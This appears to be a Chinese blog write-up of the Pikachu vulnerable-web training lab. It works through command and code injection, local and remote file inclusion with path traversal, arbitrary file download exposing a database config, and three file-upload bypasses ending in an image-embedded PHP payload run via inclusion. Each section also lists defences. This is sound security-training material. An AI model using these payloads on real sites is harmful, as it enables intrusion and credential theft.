---
title: "Pikachu 靶场实战：RCE、文件包含、文件下载与文件上传"
date: 2026-12-02
slug: pikachu-rce-file-inclusion-and-upload
description: "一次把四个高危模块打通：命令执行与代码执行、本地/远程文件包含、任意文件下载与源码泄露、三种上传校验的绕过，含完整 payload、实测结果与踩坑记录。"
categories:
    - 网络安全
tags:
    - RCE
    - 文件包含
    - 文件上传
    - 文件下载
    - Pikachu
image: images/cover.jpg
---

前三个模块偏“读”，后两个偏“写”，但它们最终都指向同一个结果：拿到服务器上的代码执行权。本文按 RCE → 文件包含 → 文件下载 → 文件上传 的顺序，记录每一关的后端逻辑、可用 payload、实测现象，以及几个真正卡住人的细节。

<!--more-->

## 一、RCE（远程命令/代码执行）

RCE 分两条路：把用户输入拼进系统命令，或者拼进 PHP 代码。两条路一旦成立，服务器基本就归攻击者所有。

### 1.1 命令执行：exec "ping"

页面提供一个 IP 输入框，点“ping”后执行系统命令。后端逻辑只有一行关键代码：

```php
$ip = $_POST['ipaddress'];
$result .= shell_exec('ping '.$ip);   // 直接拼接，零过滤
```

输入内容被原样拼到 `ping` 后面，插入命令分隔符就能追加执行任意命令。

**验证 payload（Windows）**：

| 输入 | 预期结果 |
| --- | --- |
| `127.0.0.1` | 正常 ping 4 个包，`Sent = 4, Received = 4, Lost = 0` |
| `127.0.0.1 & whoami` | ping 结束后追加一行用户名，例如 `n2263` |
| `127.0.0.1 & ipconfig` | 输出网卡配置 |
| `127.0.0.1 & dir` | 列出当前目录 |

Windows 用 `&` 串联命令，Linux 用 `;`、`|` 或 `&&`。

<!-- 截图位置：RCE 命令执行，ping 结果之后追加输出 whoami 用户名 -->
![RCE 命令执行 ping 与 whoami](images/rce-ping.png)

**一个环境坑**：Windows 的 ping 和 ipconfig 输出是 GBK 中文，页面按 UTF-8 渲染，中文会变成一串黑块乱码。这不影响判断，看英文即可——`TTL=128`、`Packets`、用户名都是 ASCII。

### 1.2 代码执行：exec "eval"

同一个输入框，这关把内容直接丢给 `eval()`：

```php
if(@!eval($_POST['txt'])){
    // 失败提示
}
```

**验证 payload**：

| 输入 | 预期结果 |
| --- | --- |
| `phpinfo();` | 输出完整 PHP 信息页，版本 5.6.9、`Loaded Configuration File` 路径全部暴露 |
| `system('whoami');` | 页面出现 `n2263` |
| `echo "hello";` | 页面输出 hello |

必须写完整 PHP 语句且以 `;` 结尾，少了分号直接语法错误。

<!-- 截图位置：eval 关卡执行 phpinfo() 的输出，顶部可见 PHP Version 5.6.9 -->
![eval 关卡执行 phpinfo()](images/rce-eval.png)

### 1.3 危害与防御

`eval` 的危险程度高于 `shell_exec`：它等于把整个 PHP 解释器交出去，可以读写任意文件、连数据库，也能二次调用 `system()`，一步到位。

**防御**：

1. 命令参数白名单校验，或统一用 `escapeshellarg()` 转义。
2. `disable_functions` 关掉 `system`、`exec`、`shell_exec`、`passthru`、`eval`。
3. 代码执行场景严禁 `eval()`，改用固定映射分发。

## 二、文件包含（File Inclusion）

这关的核心是 `include`：文件名可控，服务器就会把任意文件当代码加载。

### 2.1 本地文件包含（LFI）

后端：

```php
$filename = $_GET['filename'];
include "include/$filename";   // 零过滤
```

页面是球员下拉框，参数名 `filename`，但下拉框只有固定值，要手工改 URL。

**穿越目录读系统文件**：

```
fi_local.php?filename=../../../../../../Windows/win.ini&submit=1
```

**层数怎么数**：包含点在 `vul\fileinclude\include\`，往上到盘根：

```
include → fileinclude → vul → pikachu → WWW → phpstudy_pro → D:\
```

6 层 `../`，再拼 `Windows/win.ini`。页面顶部会出现：

```
for 16-bit app support [fonts] [extensions] [mci extensions] [files] [Mail] MAPI=1
```

<!-- 截图位置：本地包含穿越 6 层目录读取 C:\Windows\win.ini，页顶输出 [fonts] 等内容 -->
![本地文件包含读取 win.ini](images/fi-local.png)

读源码需要 `php://filter`：

```
?filename=php://filter/read=convert.base64-encode/resource=../fi_local.php
```

把输出做 base64 解码就能看到源码原文。这套 PHP 5.6 环境下不一定生效，可作为备选手法记录。

### 2.2 远程文件包含（RFI）

`fi_remote.php` 同样是零过滤的 `include "$filename"`，但多了一个前提：

```php
if(!ini_get('allow_url_include')){ // 直接拦截
```

PHP 默认 `allow_url_include = Off`，页面会红字警告。临时开启后即可包含远程地址：

```
?filename=http://localhost/remote_payload.txt&submit=1
```

远程文件内容为 `<?php echo "REMOTE_INCLUDE_SUCCESS"; ?>`，页面顶部直接输出 `REMOTE_INCLUDE_SUCCESS`，说明远程代码在靶场服务器上执行。

**注意**：测试完成后要把 `allow_url_include` 改回 `Off` 并重启 `php-cgi`，否则等于给整站留了后门。

<!-- 截图位置：远程包含执行成功，页面顶部输出 REMOTE_INCLUDE_SUCCESS -->
![远程文件包含执行成功](images/fi-remote.png)

### 2.3 LFI 与 RFI 对比

| 项目 | 本地包含 | 远程包含 |
| --- | --- | --- |
| 包含来源 | 服务器本地文件 | 攻击者可控的 HTTP 地址 |
| 前置条件 | 无 | `allow_url_include = On` |
| 典型 payload | `../../../../../../Windows/win.ini` | `http://host/payload.txt` |
| 危害上限 | 读源码、读配置，配合上传拿 shell | 直接执行任意代码，等同 getshell |
| 现实发生率 | 高 | 低，需危险配置开启 |

### 2.4 防御

1. 不用用户输入直接拼文件名，改用白名单或固定映射。
2. 必须动态包含时，`basename()` 剥离路径、校验后缀、限制目录。
3. 生产环境保持 `allow_url_include = Off`、`allow_url_fopen = Off`。
4. 用 `open_basedir` 把脚本限制在站点目录内。

## 三、不安全文件下载

页面是球员头像列表，下载链接形如：

```
execdownload.php?filename=kb.png
```

后端：

```php
$file_path = "download/{$_GET['filename']}";
$file_path = iconv("utf-8","gb2312",$file_path);
if(!file_exists($file_path)){ /* 提示不存在 */ }
```

只判断文件存在，然后原样读取输出，**路径完全不校验**。

### 3.1 实测可下载的目标

| payload | 结果 |
| --- | --- |
| `../execdownload.php` | 1099 字节，PHP 源码原文 |
| `../../../inc/config.inc.php` | 697 字节，数据库配置 |
| `../../../index.php` | 3955 字节，站点入口 |

下载到的配置内容：

```
DBHOST: 127.0.0.1
DBUSER: root
DBPW:   root
DBNAME: pikachu
DBPORT: 3306
```

拿到这组信息相当于拿到数据库直连凭据。

<!-- 截图位置：下载 config.inc.php 得到数据库连接配置，DBUSER/DBPW 均为 root -->
![下载 config.inc.php 得到的数据库配置](images/download-config.png)

### 3.2 一个容易被误判的坑

网上很多教程写 `../../../../../../Windows/win.ini` 能读，但这套靶场在 `D:` 盘，6 层 `../` 到顶只能停在 `D:\`，而 `Windows` 目录在 `C:\`——**路径穿越不能跨盘符**，所以必然提示“文件不存在”。

这不是 payload 写错，是环境差异。判断时要先确认目标文件在哪个盘，再决定读什么。

### 3.3 防御

1. `filename` 只允许白名单文件名。
2. 用 `basename()` 剥离路径，再用 `realpath()` 校验必须落在允许目录内。
3. 下载目录与站点源码隔离，禁止访问上级目录。

## 四、不安全文件上传

三关，防护一层比一层严，绕过方式也各不相同。

### 4.1 client check（前端校验）

后端不检查后缀，只在网页里用 JS 的 `checkFileExt()` 拦截：

```javascript
<input type="file" name="uploadfile" onchange="checkFileExt(this.value)"/>
```

选 `.php` 会立刻弹“上传的文件不符合要求”。

**绕过**：F12 打开控制台执行

```javascript
document.querySelector('input[type=file]').removeAttribute('onchange')
```

删掉校验绑定后重新选择文件即可上传，保存路径 `uploads/shell.php`。

<!-- 截图位置：client check 删掉 onchange 后上传 php 成功，保存路径 uploads/shell.php -->
![client check 绕过前端校验后上传成功](images/upload-client.png)

**结论**：前端校验跑在攻击者机器上，等于没有。

### 4.2 MIME type（伪造 Content-Type）

后端检查 `$_FILES['uploadfile']['type']`，只认 jpeg/png/gif：

```php
if(!in_array($_FILES[$key]['type'], $mime)){
    // 拦截
}
```

这个值由客户端提交，改掉即可：

```bash
curl -F "uploadfile=@shell.php;type=image/png" -F "submit=1" \
  http://localhost/pikachu/vul/unsafeupload/servercheck.php
```

上传成功，路径 `uploads/shell3.php`，访问直接执行。

<!-- 截图位置：伪造 Content-Type 为 image/png 后上传 php 成功，保存路径 uploads/shell3.php -->
![伪造 MIME 类型上传 php 成功](images/upload-mime.png)

**结论**：必须用 `finfo_file()` 读文件真实类型，不能信任 `$_FILES['type']`。

### 4.3 getimagesize（图片马）

这关最严：后缀白名单 + `getimagesize()` 真实读图片头，伪造 MIME 无效，必须是合法图片。

思路是做**图片马**：在合法 PNG 里追加 PHP 代码，图片头通过校验，代码留待文件包含执行。

```php
$png = [1x1 PNG 字节];
$code = '<?php echo "IMAGE_MARK_OK"; ?>';
file_put_contents('shell.png', $png . $code);
```

上传成功，拿到随机文件名（每次上传都不同，以页面回显为准）：

```
uploads/2026/12/02/<随机名>.png
```

再用本地包含解析它：

```
fi_local.php?filename=../../unsafeupload/uploads/2026/12/02/<随机名>.png&submit=1
```

页面先输出一串 PNG 二进制乱码，末尾出现 `IMAGE_MARK_OK`。

<!-- 截图位置：包含图片马后，页面先输出 PNG 二进制乱码，末尾出现 IMAGE_MARK_OK -->
![包含图片马后 PHP 代码执行](images/upload-imagemark.png)

**为什么必须配合包含**：Web 服务器按扩展名决定是否交给 PHP 解析，`.png` 会被当静态图片直接返回，代码不执行。必须借 `include` 强制解析，链条才闭环。

**实测经验**：第一次用 Pikachu 自带的 127 KB 大图做图片马，包含失败——PNG 二进制里的特殊字节会干扰 PHP 解析器，出现 `Unexpected character in input` 后代码不再执行。换成 100 字节的 1×1 PNG，一次成功。**图片马不是越大越好，二进制越干净越好。**

### 4.4 三关对照

| 关卡 | 防护 | 缺陷 | 绕过 |
| --- | --- | --- | --- |
| client check | 前端 JS 校验后缀 | 只存在于浏览器 | 删 `onchange` / 禁用 JS / 直接改包 |
| MIME type | 检查 `$_FILES['type']` | 该值由客户端自填 | 改 `Content-Type: image/png` |
| getimagesize | 后缀白名单 + 图片头校验 | 只读文件头，不读尾部 | 图片马 + 文件包含 |

### 4.5 防御

1. 后缀白名单 + 强制重命名，不保留用户原始文件名。
2. 用 `finfo_file()` 判断真实类型。
3. 对图片做二次渲染（`imagecreatefrompng` 后重新保存），把尾部代码洗掉。
4. 上传目录关闭 PHP 解析（`php_admin_flag engine off`），即使传上去了也执行不了。

## 五、四个模块的共同经验

| 经验 | 说明 |
| --- | --- |
| 前端校验等于没校验 | 代码在攻击者机器上，随时可关 |
| 客户端声明的类型不可信 | MIME、后缀都能伪造，只有文件内容是真实的 |
| 路径穿越受盘符与权限限制 | 跨盘读不到 Windows 目录，先确认目标在哪个盘 |
| 单点漏洞要串成链 | 上传 + 包含、下载 + 源码审计，组合起来危害翻倍 |
| 每关先读源码 | 知道校验点在哪，才知道绕过什么，比盲试 payload 快得多 |
